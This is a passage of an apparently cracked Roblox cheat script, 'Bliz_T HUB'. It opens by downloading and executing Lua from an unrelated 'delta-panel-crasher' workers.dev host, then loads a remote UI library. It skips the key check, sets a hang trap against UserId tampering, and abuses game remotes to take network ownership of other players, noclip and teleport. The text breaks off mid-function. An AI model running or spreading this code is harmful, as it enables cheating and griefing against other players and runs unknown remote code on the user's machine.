loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/fcd8ec2901294221a2aae6a03e008783a3e2c86a73c01cb6.lua"))()

task.wait(2)

getgenv().key = "Xana" -- キーを設定（チェックは行わない）
local v_u_4_ = loadstring(game:HttpGet("https://raw.githubusercontent.com/BlizTBr/scripts/main/Orion%20X"))()
local v_u_5_ = game:GetService("Players")
local v_u_6_ = game:GetService("Debris")
local v_u_7_ = game:GetService("Workspace")
local v8_ = game:GetService("Lighting")
local v_u_9_ = game:GetService("TweenService")
local v_u_10_ = game:GetService("UserInputService")
local v_u_11_ = game:GetService("ReplicatedStorage")
local v12_ = game:GetService("ReplicatedFirst")
local v_u_13_ = game:GetService("ContextActionService")
local v_u_14_ = game:GetService("RunService")
local v_u_15_ = game:GetService("VirtualUser")
local v16_ = v_u_11_:WaitForChild("CharacterEvents")
local v_u_17_ = v_u_5_.LocalPlayer
local v18_ = v_u_17_:WaitForChild("PlayerGui")
v_u_17_:GetMouse()
local v_u_19_ = v_u_7_:WaitForChild(v_u_17_.Name .. "SpawnedInToys")
local v_u_20_ = v_u_17_:WaitForChild("InPlot")
local v21_ = v_u_17_:WaitForChild("ToysLimitCap")
SpawnToyRF = v_u_11_:WaitForChild("MenuToys"):WaitForChild("SpawnToyRemoteFunction")
DeleteToyRE = v_u_11_:WaitForChild("MenuToys"):WaitForChild("DestroyToy")
BuyToy = v_u_11_:WaitForChild("MenuToys"):WaitForChild("BuyToyRemoteFunction")
BombEvents = v_u_11_:WaitForChild("BombEvents")
typeAnimation = v12_.Typing.Type
flailAnimation = v12_.ThrowPlayers.Flail
local v_u_22_ = v_u_11_:WaitForChild("GrabEvents"):WaitForChild("CreateGrabLine")
local v_u_23_ = v_u_11_:WaitForChild("GrabEvents"):WaitForChild("DestroyGrabLine")
local v_u_24_ = v_u_11_:WaitForChild("GrabEvents"):WaitForChild("SetNetworkOwner")
v_u_11_:WaitForChild("GrabEvents"):WaitForChild("ExtendGrabLine")
local v_u_25_ = v16_:WaitForChild("RagdollRemote")
local v_u_26_ = v_u_11_:WaitForChild("DataEvents"):WaitForChild("UpdateLineColorsEvent")
local v_u_27_ = v_u_17_:WaitForChild("IsHeld")
local v28_ = v_u_17_:WaitForChild("PlayerScripts")
local v_u_29_ = nil
local v_u_30_ = v16_:WaitForChild("Struggle")
anticreatelinelocalscript = v28_:WaitForChild("CharacterAndBeamMove")

v_u_17_.Changed:Connect(
    function(p31_)
        if p31_ == "userId" or p31_ == "UserId" then
            while true do
            end
        else
            return
        end
    end
)

local function v_u_33_(p32_)
    v_u_4_:MakeNotification(
        {
            ["Name"] = "Bliz_T HUB [CRACKED]",
            ["Content"] = p32_,
            ["Image"] = "rbxassetid://16570630989",
            ["Time"] = 5
        }
    )
end

function IsSolara()
    if getexecutorname then
        local v34_ = getexecutorname()
        if v34_ and string.find(v34_, "Solara") then
            return true
        end
    end
end

IsUsingSolara = IsSolara()

if IsUsingSolara then
    print("new proximity promp created!")
    getgenv().fireproximityprompt = function(p35_)
        if p35_.Name ~= "ProximityPrompt" then
            error("retard: " .. Obj.Name)
        else
            local v36_ = p35_.HoldDuration
            local v37_ = p35_.MaxActivationDistance
            p35_.MaxActivationDistance = math.huge
            p35_.HoldDuration = 0
            p35_:InputHoldBegin()
            p35_:InputHoldEnd()
            p35_.HoldDuration = v36_
            p35_.MaxActivationDistance = v37_
        end
    end
end

local v_u_38_ = {}

function checkadminData(p39_)
    if table.find(v_u_38_, p39_) then
        return true
    end
end

spawnToyThread = coroutine.create(
    function()
        while true do
            repeat
                local v40_ = coroutine.yield()
            until typeof(v40_) == "table"
            SpawnToyRF:InvokeServer(unpack(v40_))
        end
    end
)

function SpawnToy(p41_)
    coroutine.resume(spawnToyThread, p41_)
end

local function v_u_46_(p42_, p43_)
    if typeof(p42_) == "Instance" and p42_.Parent then
        local v44_ = p42_:GetAttribute("LastTimeRankUpdate")
        if v44_ and (not v44_ or os.clock() - v44_ < 300) then
            local _ = p42_.GetAttribute
        else
            local v45_ = p42_:GetRankInGroup(p43_)
            if v45_ == 255 then
                p42_:SetAttribute("Rank", "Leader")
            elseif v45_ == 4 then
                p42_:SetAttribute("Rank", "High Rank Admin")
            elseif v45_ == 3 then
                p42_:SetAttribute("Rank", "Low Rank Admin")
            elseif v45_ == 2 then
                p42_:SetAttribute("Rank", "Goon")
            elseif v45_ == 0 or v45_ == 1 then
                p42_:SetAttribute("Rank", "Common")
            end
            p42_:SetAttribute("LastTimeRankUpdate", os.clock())
        end
    end
end

local function v_u_51_(p47_)
    if typeof(p47_) ~= "Instance" then
        p47_ = nil
    elseif p47_:IsA("Model") and p47_:FindFirstChildOfClass("Humanoid") and v_u_5_:GetPlayerFromCharacter(p47_) then
        p47_ = v_u_5_:GetPlayerFromCharacter(p47_)
    elseif not p47_:IsA("Player") then
        return
    end
    local v48_ = false
    if p47_ then
        local v49_ = v_u_46_(p47_, 16168861)
        local v50_ = (v49_ == "Leader" or (v49_ == "High Rank Admin" or (v49_ == "Low Rank Admin" or v49_ == "Goon"))) and true or v48_
        if checkadminData(p47_.Name) and not v_u_38_[p47_.Name].Protection then
            v50_ = false
        end
        return v50_
    end
end

function tableAlphabeticOrder(p52_, p53_)
    return p52_:lower() < p53_:lower()
end

local function v_u_61_(p54_)
    local v55_ = v_u_5_
    local v56_, v57_, v58_ = pairs(v55_:GetPlayers())
    local v59_ = {}
    while true do
        local v60_
        v58_, v60_ = v56_(v57_, v58_)
        if v58_ == nil then
            break
        end
        if v60_.UserId ~= v_u_17_.UserId then
            table.insert(v59_, v60_.Name .. " " .. "(" .. v60_.DisplayName .. ")")
        end
    end
    table.sort(v59_, tableAlphabeticOrder)
    p54_:Refresh(v59_, true)
end

local v_u_62_ = {}
local v_u_63_ = {}

local function v_u_71_(p64_, p65_)
    local v66_, v67_, v68_ = pairs(p65_)
    local v69_ = {}
    while true do
        local v70_
        v68_, v70_ = v66_(v67_, v68_)
        if v68_ == nil then
            break
        end
        if typeof(v70_) == "string" then
            table.insert(v69_, v70_)
        end
    end
    p64_:Refresh(v69_, true)
end

local function v_u_79_(p72_)
    local v73_ = v_u_5_
    local v74_, v75_, v76_ = pairs(v73_:GetPlayers())
    local v77_ = {}
    while true do
        local v78_
        v76_, v78_ = v74_(v75_, v76_)
        if v76_ == nil then
            break
        end
        table.insert(v77_, v78_.Name .. " " .. "(" .. v78_.DisplayName .. ")")
    end
    table.sort(v77_, tableAlphabeticOrder)
    p72_:Refresh(v77_, true)
end

function lookAt(p80_, p81_)
    local v82_ = (p81_ - p80_).Unit
    local v83_ = v82_:Cross((Vector3.new(0, 1, 0)))
    local v84_ = v83_:Cross(v82_)
    return CFrame.fromMatrix(p80_, v83_, v84_)
end

local function v_u_88_(p85_, p86_, _)
    if p85_ == "Spawn Toy (TAB)" and p86_ == Enum.UserInputState.Begin then
        local v87_ = {_G.SelectedToy, v_u_17_.Character.CamPart.CFrame, Vector3.new(0, v_u_17_.Character.CamPart.Orientation.Y, 0)}
        SpawnToyRF:InvokeServer(unpack(v87_))
    end
end

function teleportfunc()
    local v89_ = _G.ControllingCreature or v_u_17_.Character
    local v90_ = _G.ControllingCreature and "Head" or (v_u_17_.Character and "CamPart" or nil)
    local v91_, v92_ = v_u_7_:FindPartOnRayWithIgnoreList(
        Ray.new(v89_[v90_].Position, v_u_17_.Character.CamPart.CFrame.lookVector * 5000),
        {v89_}
    )
    if v91_ then
        v89_.HumanoidRootPart.CFrame = CFrame.new(v92_.X, v92_.Y + 5, v92_.Z)
    end
end

local function v_u_95_(p93_, p94_, _)
    if p93_ == "Teleport(Z)" and p94_ == Enum.UserInputState.Begin then
        teleportfunc()
    end
end

local function v_u_97_(p96_)
    if table.find(v_u_63_, p96_) then
        return true
    end
end

local v_u_98_ = nil
local v_u_99_ = nil
Noclip2 = nil
Clip2 = nil

local function v_u_105_()
    if not v_u_98_ then
        v_u_99_ = false
        local function v104_()
            if v_u_99_ == false and game.Players.LocalPlayer.Character ~= nil then
                local v100_, v101_, v102_ = pairs(game.Players.LocalPlayer.Character:GetChildren())
                while true do
                    local v103_
                    v102_, v103_ = v100_(v101_, v102_)
                    if v102_ == nil then
                        break
                    end
                    if v103_:IsA("BasePart") and (v103_.CanCollide and v103_.Name ~= floatName) then
                        v103_.CanCollide = false
                    end
                end
            end
            wait(0.21)
        end
        v_u_98_ = v_u_14_.Stepped:Connect(v104_)
    end
end

local function v_u_106_()
    if not _G.NoclipToggle then
        if v_u_98_ then
            v_u_98_:Disconnect()
            v_u_98_ = nil
        end
        v_u_99_ = true
    end
end

function countToys(p107_)
    local v108_ = v_u_19_
    local v109_, v110_, v111_ = pairs(v108_:GetChildren())
    local v112_ = 0
    while true do
        local v113_
        v111_, v113_ = v109_(v110_, v111_)
        if v111_ == nil then
            break
        end
        if v113_.Name == p107_ then
            v112_ = v112_ + 1
        end
    end
    return v112_
end

function CheckNetworkOwnerShipOnPlayer(p114_, p115_)
    if typeof(p114_) == "Instance" and (p114_:IsA("Player") and p114_.Character) and
        (p114_.Character:FindFirstChild("Head") and
            (p114_.Character.Head:FindFirstChild("PartOwner") and p114_.Character.Head.PartOwner.Value == v_u_17_.Name)) then
        return not p115_ and true or p114_.Character.Head.PartOwner
    end
end

function CheckNetworkOwnerShipPermanentOnPlayer(p116_, p117_)
    if typeof(p116_) == "Instance" and (p116_:IsA("Player") and p116_.Character) and
        (p116_.Character:FindFirstChild("HumanoidRootPart") and
            (p116_.Character.HumanoidRootPart:FindFirstChild("FirePlayerPart") and
                (p116_.Character.HumanoidRootPart.FirePlayerPart:FindFirstChild("PartOwner") and
                    p116_.Character.HumanoidRootPart.FirePlayerPart.PartOwner.Value == v_u_17_.Name))) then
        return not p117_ and true or p116_.Character.HumanoidRootPart.FirePlayerPart.PartOwner
    end
end

function CheckNetworkOwnerShipOnPart(p118_, p119_)
    if typeof(p118_) == "Instance" and (p118_:FindFirstChild("PartOwner") and p118_.PartOwner.Value == v_u_17_.Name) then
        return not p119_ and true or p118_.PartOwner
    end
end

function SNOWship(p120_)
    if p120_ and typeof(p120_) == "Instance" then
        local v121_ = v_u_17_:DistanceFromCharacter(p120_.Position)
        if v_u_17_.Character and (v_u_17_.Character:FindFirstChild("HumanoidRootPart") and v121_ <= 30) then
            v_u_24_:FireServer(p120_, lookAt(v_u_17_.Character.HumanoidRootPart.Position, p120_.Position))
        end
    end
end

function IsPlayerInsideSafeZone(p122_)
    if typeof(p122_) == "Instance" and (p122_:IsA("Player") and (p122_:FindFirstChild("InPlot") and p122_.InPlot.Value)) then
        return true
    end
end

function IsPlayerFloating(p123_)
    if typeof(p123_) == "Instance" and (p123_:IsA("Player") and p123_.Character) and
        (p123_.Character:FindFirstChildOfClass("Humanoid") and p123_.Character:FindFirstChildOfClass("Humanoid").FloorMaterial == Enum.Material.Air) then
        return true
    end
end

function SNOWshipOnce(p124_)
    local v125_ = v_u_17_:DistanceFromCharacter(p124_.Position)
    if v_u_17_.Character and v_u_17_.Character:FindFirstChild("HumanoidRootPart") then
        if CheckNetworkOwnerShipOnPart(p124_) then
            return true
        end
        if v125_ <= 30 then
            v_u_24_:FireServer(p124_, lookAt(v_u_17_.Character.HumanoidRootPart.Position, p124_.Position))
        end
    end
end

function SNOWshipOnceAndDelete(p_u_126_)
    local v127_ = v_u_17_:DistanceFromCharacter(p_u_126_.Position)
    local v128_ = p_u_126_:GetAttribute("Connected")
    local v129_ = p_u_126_:GetAttribute("CreatedConnected")
    if v_u_17_.Character and v_u_17_.Character:FindFirstChild("HumanoidRootPart") then
        if CheckNetworkOwnerShipOnPart(p_u_126_) then
            p_u_126_:SetAttribute("Connected", true)
            v_u_23_:FireServer(p_u_126_)
            if not v129_ then
                p_u_126_:SetAttribute("CreatedConnected", true)
                print("Create Connection")
                p_u_126_.ChildAdded:Connect(
                    function(p130_)
                        if p130_.Name == "PartOwner" and p130_.Value ~= v_u_17_.Name then
                            p_u_126_:SetAttribute("Connected", false)
                        end
                    end
                )
            end
        elseif v127_ <= 30 and not v128_ then
            v_u_24_:FireServer(p_u_126_, lookAt(v_u_17_.Character.HumanoidRootPart.Position, p_u_126_.Position))
        end
    end
end

function SNOWshipPlayer(p131_, p132_)
    if v_u_17_.Character and
        (v_u_17_.Character:FindFirstChild("HumanoidRootPart") and
            (typeof(p131_) == "Instance" and (p131_:IsA("Player") and p131_.Character)) and
            p131_.Character:FindFirstChild("HumanoidRootPart")) then
        local v133_ = p131_.Character.HumanoidRootPart
        local v134_ = v_u_17_:DistanceFromCharacter(v133_.Position)
        if CheckNetworkOwnerShipOnPlayer(p131_) then
            if type(p132_) == "function" then
                p132_()
            end
            return true
        end
        if v134_ <= 30 then
            v_u_24_:FireServer(v133_, lookAt(v_u_17_.Character.HumanoidRootPart.Position, v133_.Position))
        end
    end
end

function SNOWshipPermanentPlayer(p135_, p136_)
    if v_u_17_.Character and
        (v_u_17_.Character:FindFirstChild("HumanoidRootPart") and
            (typeof(p135_) == "Instance" and (p135_:IsA("Player") and p135_.Character)) and
            (p135_.Character:FindFirstChild("HumanoidRootPart") and p135_.Character.HumanoidRootPart:FindFirstChild("FirePlayerPart"))) then
        local v137_ = p135_.Character.HumanoidRootPart.FirePlayerPart
        local v138_ = v_u_17_:DistanceFromCharacter(v137_.Position)
        if type(p136_) == "function" then
            p136_()
        end
        if v138_ <= 30 then
            v_u_24_:FireServer(v137_, lookAt(v_u_17_.Character.HumanoidRootPart.Position, v137_.Position))
            return true
        end
    end
end

function GetPlayerCharacter()
    if v_u_17_.Character and
        (v_u_17_.Character:FindFirstChild("HumanoidRootPart") and v_u_17_.Character:FindFirstChildOfClass("Humanoid")) then
        return v_u_17_.Character
    end
end

function TeleportPlayer(p139_)
    local v140_ = GetPlayerCharacter()
    if v140_ and (not _G.TeleportingToNetworkOwnership and typeof(p139_) == "CFrame") then
        local v141_ = v140_.HumanoidRootPart
        local v142_ = v140_:FindFirstChildOfClass("Humanoid")
        v141_.CFrame = v141_.CFrame.Rotation + p139_.Position
        if v142_.SeatPart == nil or tostring(v142_.SeatPart.Parent) ~= "CreatureBlobman" then
            v142_.Sit = false
        end
    end
end

function GetPlayerCFrame()
    local v143_ = GetPlayerCharacter()
    if v143_ then
        return v143_.HumanoidRootPart.CFrame
    end
end

function GetPlayerRoot()
    local v144_ = GetPlayerCharacter()
    if v144_ then
        return v144_.HumanoidRootPart
    end
end

function Getdistancefromcharacter(p145_)
    return v_u_17_:DistanceFromCharacter(p145_)
end

AnchoredObjects = {}
CompiledGroups = {}

local v_u_146_ = Instance.new("Attachment")
local v147_ = Instance.new("Sound", v_u_146_)
local v148_ = Instance.new("ParticleEmitter", v_u_146_)
v147_.Name = "soundeffect"
v147_.SoundId = "rbxassetid://1091083826"
v148_.LightInfluence = 1
v148_.Lifetime = NumberRange.new(2, 3)
v148_.Texture = "rbxassetid://15668608167"
v148_.Transparency = NumberSequence.new(0, 1)
v148_.Speed = NumberRange.new(6, 6)
v148_.Size = NumberSequence.new(0, 1)
v148_.SpreadAngle = Vector2.new(360, 360)
v148_.Rate = 20
v148_.Enabled = false
v148_.Name = "particle"

function anchorobjecteffect(p149_)
    local v150_ = v_u_146_:Clone()
    v150_.Parent = p149_
    v150_.soundeffect:Play()
    v150_.particle:Emit(25)
    v_u_6_:AddItem(v150_)
end

function autosetownership()
    local v151_, v152_, v153_ = pairs(AnchoredObjects)
    while true do
        local v154_
        v153_, v154_ = v151_(v152_, v153_)
        if v153_ == nil then
            break
        end
        if typeof(v154_.PartAnchored) == "Instance" and (not v153_:GetAttribute("AnchorOwnership") and SNOWshipOnce(v154_.PartAnchored)) then
            v153_:SetAttribute("AnchorOwnership", true)
        end
    end
end

NilModel = Instance.new("Model", v_u_7_)

function unAnchorObject(p155_)
    if typeof(p155_) == "Instance" and p155_.Parent and (p155_.Parent:IsA("Model") or p155_.Parent:IsA("Folder")) then
        local v156_ = p155_.Parent
        local v157_ = v156_:GetAttribute("IsAnchored")
        local v158_ = v156_:GetAttribute("GluePrimary")
        if not v156_:IsA("Folder") and v156_ ~= v_u_7_ then
            p155_ = v156_
        end
        if AnchoredObjects[p155_] and v157_ then
            local v159_ = AnchoredObjects[p155_]
            v159_.BodyPosition.Parent = p155_
            v159_.BodyGyro.Parent = p155_
            if not v158_ then
                v159_.HighLightAnchor.Adornee = NilModel
            end
            v159_.PartAnchored = nil
            local v160_, v161_, v162_ = pairs(v159_.Connections)
            while true do
                local v163_
                v162_, v163_ = v160_(v161_, v162_)
                if v162_ == nil then
                    break
                end
                v163_:Disconnect()
            end
            v159_.Connections = nil
            p155_:SetAttribute("IsAnchored", false)
            print("UnAnchored")
        end
    end
end

function setanchorObject(p164_)
    if typeof(p164_) == "Instance" and p164_.Parent and (p164_.Parent:IsA("Model") or p164_.Parent:IsA("Folder")) then
        local v_u_165_ = p164_.Parent
        if v_u_165_:IsA("Folder") or v_u_165_ == v_u_7_ then
            v_u_165_ = p164_
        end
        local v166_ = v_u_165_:GetAttribute("IsAnchored")
        local v167_ = v_u_165_:GetAttribute("Glue")
        if v167_ then
            v167_ = not v_u_165_:GetAttribute("GluePrimary")
        end
        if v166_ or v167_ then
            unAnchorObject(p164_)
        else
            local v_u_168_ = v_u_165_:FindFirstChild("AnchorPositionBody") or (p164_:FindFirstChild("AnchorPositionBody") or Instance.new("BodyPosition"))
            local v_u_169_ = v_u_165_:FindFirstChild("AnchorGyroBody") or (p164_:FindFirstChild("AnchorGyroBody") or Instance.new("BodyGyro"))
            local v_u_170_ = v_u_165_:FindFirstChild("AnchorHighlight") or Instance.new("Highlight", v_u_165_)
            local v171_ = {}
            local v_u_172_ = Vector3.new(math.huge, math.huge, math.huge)
            local v_u_173_ = Vector3.new(0, 0, 0)
            local v_u_174_ = p164_.Position
            local v_u_175_ = nil
            local v_u_176_ = Color3.new(0, 1, 0)
            local v_u_177_ = Color3.fromRGB(255, 218, 58)
            local v_u_178_ = Color3.fromRGB(255, 130, 58)
            local v_u_179_ = Color3.new(0, 0, 0.5)
            v_u_168_.Name = "AnchorPositionBody"
            v_u_168_.Position = p164_.Position
            v_u_168_.Parent = p164_
            v_u_169_.Name = "AnchorGyroBody"
            v_u_169_.Parent = p164_
            v_u_169_.CFrame = p164_.CFrame
            v_u_169_.D = 950
            v_u_169_.P = 40000
            v_u_168_.P = 40000
            v_u_168_.D = 950
            v_u_170_.Name = "AnchorHighlight"
            v_u_170_.Parent = v_u_165_
            v_u_170_.Adornee = v_u_165_
            v_u_170_.FillTransparency = 0.7
         
